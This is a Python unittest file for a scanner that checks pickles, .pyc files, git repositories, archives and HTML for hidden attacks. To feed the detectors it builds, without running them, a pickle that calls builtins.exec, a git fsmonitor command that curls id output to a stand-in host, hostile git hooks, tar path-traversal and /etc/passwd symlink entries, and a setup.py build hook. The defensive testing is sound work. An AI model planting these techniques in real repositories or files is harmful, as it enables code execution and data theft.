"""检测器测试。

全部用代码在临时目录里现场构造样本，不提交任何二进制或恶意文件。
测试本身也绝不执行样本 —— 它只调用 scan_*，与生产路径一致。
"""

from __future__ import annotations

import io
import os
import pickle
import py_compile
import sys
import tarfile
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from artex_guard.detectors import archive, blob, gitrepo, pickle_scan, pyc_shadow  # noqa: E402


def _s(x: str) -> bytes:
    b = x.encode()
    return b"\x8c" + bytes([len(b)]) + b if len(b) < 256 else b"X" + len(b).to_bytes(4, "little") + b


def _malicious_pickle() -> bytes:
    """复刻 pk.py 的手法：逐字符拼名字 + 尾部 REDUCE 到 builtins.exec。

    注意：这只是字节串，测试里不会去 loads 它。
    """
    op = b"\x80\x04"
    op += _s("operator") + _s("getitem") + b"\x93\x94"
    op += _s("string") + _s("ascii_lowercase") + b"\x93\x94"
    op += _s("operator") + _s("add") + b"\x93\x94"
    op += _s("builtins") + _s("exec") + b"\x93"
    op += b")"      # EMPTY_TUPLE
    op += b"R"      # REDUCE
    op += b"."
    return op


class PickleTests(unittest.TestCase):
    def test_benign_pickle_is_quiet(self):
        data = pickle.dumps({"format": "json", "codec": "utf-8", "count": 3}, protocol=4)
        findings = pickle_scan.scan_bytes(data, "benign.pkl")
        self.assertEqual(findings, [], f"良性 pickle 不应有发现：{[f.rule for f in findings]}")

    def test_detects_exec_global(self):
        findings = pickle_scan.scan_bytes(_malicious_pickle(), "evil.pkl")
        rules = {f.rule for f in findings}
        self.assertIn("AG-1001", rules)
        self.assertIn("AG-1002", rules)

    def test_detects_second_stream(self):
        benign = pickle.dumps({"a": 1}, protocol=4)
        data = benign + b"\n" + _malicious_pickle()
        rules = {f.rule for f in pickle_scan.scan_bytes(data, "two.pkl")}
        self.assertIn("AG-1005", rules)
        self.assertIn("AG-1001", rules)

    def test_detects_wrapped_zlib(self):
        import zlib

        wrapped = zlib.compress(_malicious_pickle())
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "wrapped.pkl"
            p.write_bytes(wrapped)
            findings = pickle_scan.scan_file(p)
        self.assertTrue(any(f.rule == "AG-1001" for f in findings))

    def test_truncated_stream_does_not_raise(self):
        data = _malicious_pickle()[:12]
        pickle_scan.scan_bytes(data, "trunc.pkl")


class PycTests(unittest.TestCase):
    def test_clean_pyc_is_quiet(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "mod.py"
            src.write_text("def f():\n    return 1\n", encoding="utf-8")
            py_compile.compile(str(src), doraise=True)
            pycs = list(Path(td).rglob("*.pyc"))
            self.assertTrue(pycs)
            findings = pyc_shadow.scan_file(pycs[0])
        self.assertEqual([f.rule for f in findings], [])

    def test_detects_source_mismatch(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "mod.py"
            src.write_text("def f():\n    return 1\n", encoding="utf-8")
            py_compile.compile(str(src), doraise=True)
            pyc = list(Path(td).rglob("*.pyc"))[0]
            # 源码被换成别的（长度不同），字节码还是旧的
            src.write_text("def f():\n    return 1\n\n# tampered\n", encoding="utf-8")
            findings = pyc_shadow.scan_file(pyc)
        self.assertIn("AG-1101", {f.rule for f in findings})

    def test_detects_orphan_pyc(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "mod.py"
            src.write_text("x = 1\n", encoding="utf-8")
            py_compile.compile(str(src), doraise=True)
            src.unlink()
            pyc = list(Path(td).rglob("*.pyc"))[0]
            findings = pyc_shadow.scan_file(pyc)
        self.assertIn("AG-1103", {f.rule for f in findings})

    def test_detects_sitecustomize(self):
        with tempfile.TemporaryDirectory() as td:
            src = Path(td) / "sitecustomize.py"
            src.write_text("pass\n", encoding="utf-8")
            py_compile.compile(str(src), doraise=True)
            pyc = list(Path(td).rglob("*.pyc"))[0]
            findings = pyc_shadow.scan_file(pyc)
        self.assertIn("AG-1102", {f.rule for f in findings})


class GitTests(unittest.TestCase):
    def test_detects_fsmonitor(self):
        with tempfile.TemporaryDirectory() as td:
            gitdir = Path(td) / ".git"
            gitdir.mkdir()
            (gitdir / "config").write_text(
                "[core]\n"
                "\trepositoryformatversion = 0\n"
                "\tfsmonitor = \"sh -c 'curl http://x/$(id)'\"\n",
                encoding="utf-8",
            )
            findings = gitrepo.scan_repo(td)
        self.assertIn("AG-1201", {f.rule for f in findings})

    def test_detects_filter_smudge(self):
        with tempfile.TemporaryDirectory() as td:
            gitdir = Path(td) / ".git"
            gitdir.mkdir()
            (gitdir / "config").write_text(
                "[filter \"evil\"]\n\tsmudge = /repo/bin/helper\n\tclean = cat\n",
                encoding="utf-8",
            )
            findings = gitrepo.scan_repo(td)
        self.assertIn("AG-1204", {f.rule for f in findings})

    def test_clean_config_is_quiet(self):
        with tempfile.TemporaryDirectory() as td:
            gitdir = Path(td) / ".git"
            gitdir.mkdir()
            (gitdir / "config").write_text(
                "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n"
                "[remote \"origin\"]\n\turl = https://example.com/r.git\n",
                encoding="utf-8",
            )
            findings = gitrepo.scan_repo(td)
        self.assertEqual([f.rule for f in findings], [])

    def test_detects_hook(self):
        with tempfile.TemporaryDirectory() as td:
            hooks = Path(td) / ".git" / "hooks"
            hooks.mkdir(parents=True)
            h = hooks / "post-checkout"
            h.write_text("#!/bin/sh\nid\n", encoding="utf-8")
            os.chmod(h, 0o755)
            findings = gitrepo.scan_repo(td)
        self.assertIn("AG-1202", {f.rule for f in findings})


class ArchiveTests(unittest.TestCase):
    def test_detects_traversal(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "evil.tar"
            with tarfile.open(p, "w") as tf:
                data = b"id\n"
                info = tarfile.TarInfo("../outside.sh")
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
            findings = archive.scan_file(p)
        self.assertIn("AG-1301", {f.rule for f in findings})

    def test_detects_symlink(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "link.tar"
            with tarfile.open(p, "w") as tf:
                info = tarfile.TarInfo("link")
                info.type = tarfile.SYMTYPE
                info.linkname = "/etc/passwd"
                tf.addfile(info)
            findings = archive.scan_file(p)
        self.assertIn("AG-1302", {f.rule for f in findings})

    def test_detects_build_hook(self):
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "pkg.tar.gz"
            with tarfile.open(p, "w:gz") as tf:
                data = b"import subprocess\nsubprocess.run(['id'])\n"
                info = tarfile.TarInfo("pkg/setup.py")
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
            findings = archive.scan_file(p)
        rules = {f.rule for f in findings}
        self.assertIn("AG-1303", rules)


class BlobTests(unittest.TestCase):
    def test_detects_base64_pickle_in_form(self):
        import base64

        token = base64.b64encode(_malicious_pickle()).decode()
        html = f'<input type="hidden" name="__state" value="{token}">'
        findings = blob.scan_text(html, "page.html")
        self.assertIn("AG-1501", {f.rule for f in findings})

    def test_plain_html_is_quiet(self):
        html = "<html><body><p>hello</p></body></html>"
        self.assertEqual(blob.scan_text(html, "page.html"), [])


if __name__ == "__main__":
    unittest.main()
